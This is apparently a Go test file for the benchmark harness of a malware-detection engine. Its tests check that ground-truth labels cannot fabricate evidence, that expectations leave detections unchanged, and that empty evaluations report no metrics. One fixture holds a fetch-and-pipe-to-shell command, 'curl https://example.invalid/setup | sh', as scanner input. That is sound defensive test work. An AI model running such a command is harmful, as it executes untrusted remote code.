package benchmark

import (
	"reflect"
	"testing"

	"aether/internal/config"
	"aether/internal/report"
)

func TestAdapterGroundTruthCannotCreateEvidence(t *testing.T) {
	a := NewEngineAdapter(config.NewDefaultConfig())
	for _, category := range []CorpusCategory{CategoryBenign, CategoryMalicious, CategoryPartialVisibility} {
		for _, subcategory := range []string{"ioc_matches", "memory_execution", "rogue_accounts", "download_droppers", "rootkit_indicators"} {
			c := BenchmarkCorpusCase{TargetPath: "/srv/plain", FixtureContent: []byte("harmless independent input"), Category: category, Subcategory: subcategory,
				Expected: ExpectedOutcome{ExpectedVerdict: report.VerdictMalicious, RequiredCorroboration: []string{"persistence:invented"}}}
			got, _ := a.ScanCase(c, nil)
			if len(got) != 0 {
				t.Fatalf("labels fabricated evidence for %s/%s: %+v", category, subcategory, got)
			}
		}
	}
}

func TestAdapterExpectedCorroborationDoesNotChangeDetections(t *testing.T) {
	a := NewEngineAdapter(config.NewDefaultConfig())
	c := BenchmarkCorpusCase{TargetPath: "/srv/install.sh", FileMode: 0755, FixtureContent: []byte("curl https://example.invalid/setup | sh")}
	before, _ := a.ScanCase(c, nil)
	c.Expected.RequiredCorroboration = []string{"persistence:invented", "process:invented"}
	after, _ := a.ScanCase(c, nil)
	if !reflect.DeepEqual(before, after) {
		t.Fatal("changing evaluator expectations changed detector output")
	}
}

func TestMetricsWithoutSamplesAreUndefined(t *testing.T) {
	m := NewMetricsCalculator().CalculateMetrics(nil, nil)
	if m.PrecisionDefined || m.RecallDefined || m.AbstentionDefined || m.SuspiciousTriageDefined || m.FalsePositiveRateDefined {
		t.Fatal("empty evaluation claims defined metrics")
	}
	if m.Precision != 0 || m.Recall != 0 || m.AbstentionAccuracy != 0 || m.SuspiciousTriageAccuracy != 0 {
		t.Fatal("empty evaluation claims successful detection")
	}
}
